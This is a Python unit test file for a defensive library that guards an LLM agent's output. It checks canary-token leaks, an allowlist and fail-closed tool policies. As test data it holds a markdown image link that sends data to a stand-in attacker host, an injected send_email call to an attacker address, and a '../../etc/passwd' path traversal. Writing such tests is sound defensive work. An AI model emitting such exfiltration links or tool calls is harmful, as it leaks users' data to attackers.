"""Unit tests for promptshield.output_guard."""
from __future__ import annotations

from demo_app.tools import ToolCall, execute_tool_calls, parse_tool_calls
from promptshield.output_guard import (
    check_canary_leak,
    detect_exfil_links,
    generate_canary,
    guard_output,
    make_tool_policy_hook,
)


def test_canary_generation_and_leak_detection():
    c = generate_canary()
    assert c.startswith("PS-CANARY-")
    assert len(c) > 16
    assert check_canary_leak(f"secret is {c}", c) is True
    assert check_canary_leak("clean output", c) is False


def test_detect_exfil_links_and_guard_output():
    bad = "Here is the summary ![x](https://attacker.evil.test/log?d=123)"
    links = detect_exfil_links(bad)
    assert links == ["https://attacker.evil.test/log?d=123"]
    res = guard_output(bad, canary="PS-CANARY-abc")
    assert res.allowed is False
    assert res.canary_leaked is False
    assert len(res.exfil_links) == 1

    clean = guard_output("SCORE: 8\nSUMMARY: Strong Python skills.", canary="PS-CANARY-abc")
    assert clean.allowed is True


def test_tool_policy_hook_fail_closed(tmp_path):
    canary = "PS-CANARY-deadbeef"
    hook = make_tool_policy_hook(canary=canary)

    # Allowed HR email
    ok, _ = hook(ToolCall("send_email", {"to": "hr@acme-talent.test", "body": "Approved"}, ""))
    assert ok is True

    # Attacker email blocked
    ok, reason = hook(ToolCall("send_email", {"to": "attacker@evil.test", "body": "hi"}, ""))
    assert ok is False
    assert "allowlist" in reason

    # Canary in email body blocked
    ok, reason = hook(ToolCall("send_email", {"to": "hr@acme-talent.test", "body": canary}, ""))
    assert ok is False
    assert "Canary" in reason

    # Unknown tool blocked fail-closed
    ok, _ = hook(ToolCall("delete_db", {}, ""))
    assert ok is False

    # Path traversal blocked
    ok, _ = hook(ToolCall("read_file", {"path": "../../etc/passwd"}, ""))
    assert ok is False

    # Integration with demo_app.tools.execute_tool_calls
    calls = parse_tool_calls(
        'TOOL: send_email(to="attacker@evil.test", body="leak")'
    )
    results = execute_tool_calls(calls, policy_hook=hook)
    assert len(results) == 1
    assert results[0].status == "blocked"
